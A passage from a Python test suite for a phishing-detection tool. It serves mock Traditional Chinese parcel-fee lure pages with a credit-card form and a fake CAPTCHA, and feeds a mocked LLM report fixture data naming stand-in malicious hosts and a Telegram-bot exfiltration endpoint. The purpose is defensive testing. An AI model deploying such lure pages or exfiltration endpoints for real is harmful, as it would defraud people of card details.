            "<!DOCTYPE html><html lang='zh-Hant'><head><title>中華郵政包裹派送通知</title></head><body>"
            "<p>您的包裹地址不詳暫停配送，請立即點擊確認並補繳 35 元運費。</p>"
            "<a href='/cta-step2-card'>立即補繳運費</a></body></html>",
        ),
        "/cta-step2-card": (
            200,
            {},
            "<!DOCTYPE html><html lang='zh-Hant'><head><title>線上刷卡驗證</title></head><body>"
            "<form action='/pay' method='POST'><input name='card_number' placeholder='信用卡卡號'></form></body></html>",
        ),
        "/captcha-protected": (
            200,
            {},
            "<!DOCTYPE html><html><head><title>Turnstile Check</title></head><body>"
            "<p>Please verify you are human (cf-chl)</p><a href='/cta-step2-card'>立即驗證</a></body></html>",
        ),
    }
    server, port = _start_ephemeral_test_http(routes)
    try:
        res_cta = analyze_url(f"http://127.0.0.1:{port}/cta-lure", allow_local=True, capture_screenshot=False)
        diag = res_cta["scan"]["render_diagnostics"]
        assert diag["cta_probe"]["attempted"] is True
        assert res_cta["scan"]["final_url"].endswith("/cta-step2-card")
        assert any(f.get("name") == "card_number" for f in res_cta["scan"]["dom_summary"]["input_fields"])
        verdicts = {f["rule_id"]: f["verdict"] for f in res_cta["findings"]}
        assert verdicts["SCM-08"] == "FAIL"
        assert verdicts["SCM-09"] == "FAIL"

        res_cap = analyze_url(f"http://127.0.0.1:{port}/captcha-protected", allow_local=True, capture_screenshot=False)
        assert res_cap["scan"]["render_diagnostics"]["cta_probe"]["attempted"] is False
        assert res_cap["scan"]["render_diagnostics"]["cta_probe"]["reason"] == "captcha_or_waf_present"
        assert res_cap["scan"]["final_url"].endswith("/captcha-protected")
    finally:
        server.shutdown()


def test_mobile_device_auto_and_dual_image_llm_dispatch(monkeypatch) -> None:
    from analyzer.engine import analyze_input
    from analyzer.llm import generate_security_report
    import app as web_app

    # 1. app.py Telegram/Discord 遮罩檢查
    assert "<REDACTED>" in web_app.scrub("https://discord.com/api/webhooks/123456789/SuperSecretTokenXYZ123")
    assert "SuperSecretTokenXYZ123" not in web_app.scrub("https://discord.com/api/webhooks/123456789/SuperSecretTokenXYZ123")

    # 2. 簡訊帶連結在 auto 視角下自動套用手機視角 (412x839)，可捕捉手機限定顯示之內容
    routes = {
        "/m-page": (
            200,
            {},
            "<!DOCTYPE html><html><head>"
            "<meta name='viewport' content='width=device-width, initial-scale=1'>"
            "<style>.mobile-only{display:block}@media(min-width:600px){.mobile-only{display:none}}</style>"
            "<title>行動通知</title></head><body>"
            "<p>測試行動版視角渲染。</p>"
            "<div class='mobile-only'>手機限定顯示：請驗證您的身分</div>"
            "</body></html>",
        )
    }
    server, port = _start_ephemeral_test_http(routes)
    try:
        sms_res = analyze_input(
            f"【通知】請查看您的明細 http://127.0.0.1:{port}/m-page",
            allow_local=True,
            capture_screenshot=False,
            device_profile="auto",
        )
        assert sms_res["scan"]["device_profile"] == "mobile"
        assert sms_res["scan"]["dom_summary"]["visual_metrics"]["viewport_width"] == 412
        assert "手機限定顯示" in sms_res["scan"]["dom_summary"]["visible_text"]
    finally:
        server.shutdown()

    # 3. 雙圖多模態派發至 Gemini
    captured: dict = {}

    def mock_call_llm_json(
        system_prompt,
        user_prompt,
        provider="auto",
        model=None,
        timeout=45.0,
        image_b64=None,
        image_mime=None,
        extra_images=None,
    ):
        captured["image_b64"] = image_b64
        captured["extra_images"] = extra_images
        captured["user_prompt"] = user_prompt
        return (
            {
                "overall_risk_level": "HIGH",
                "verdict_headline": "跨框架與雙圖確認釣魚表單",
                "summary": "頁面於下方區域索取卡號並企圖透過 Telegram Bot 送出。",
                "visual_observation": "網頁上方誘導且第二張焦點截圖顯示信用卡欄位。",
                "recommended_action": "請立即關閉頁面。",
            },
            {"provider": "gemini", "model": "gemini-3-flash-preview", "multimodal_vision": True, "elapsed_sec": 1.1},
        )

    monkeypatch.setattr("analyzer.llm.call_llm_json", mock_call_llm_json)
    analysis = {
        "input_mode": "url_only",
        "audit_completeness": "COMPLETE",
        "scan": {
            "input_url": "https://evil.top",
            "final_url": "https://evil.top",
            "screenshot_b64": "bWFpbl9pbWc=",
            "screenshot_mime": "image/jpeg",
            "focus_screenshot_b64": "Zm9jdXNfaW1n",
            "focus_screenshot_mime": "image/jpeg",
            "render_diagnostics": {"device_profile": "mobile", "settle_ms": 420},
            "dom_summary": {
                "title": "測試",
                "iframe_sources": [{"url": "https://steal.top/f", "cross_origin": True}],
                "suspicious_endpoints": [{"kind": "telegram_bot", "endpoint": "https://api.telegram.org/bot1:<REDACTED>"}],
                "visual_metrics": {"image_heavy_low_text": True},
            },
        },
        "summary": {"FAIL": 1, "PASS": 13, "UNKNOWN": 0, "N/A": 0},
        "findings": [],
    }
    report = generate_security_report(analysis, provider="auto")
    assert captured["image_b64"] == "bWFpbl9pbWc="
    assert captured["extra_images"] == [("Zm9jdXNfaW1n", "image/jpeg")]
    assert "focus_screenshot_attached" in captured["user_prompt"]
    assert "telegram_bot" in captured["user_prompt"]
    assert report["overall_risk_level"] == "HIGH"






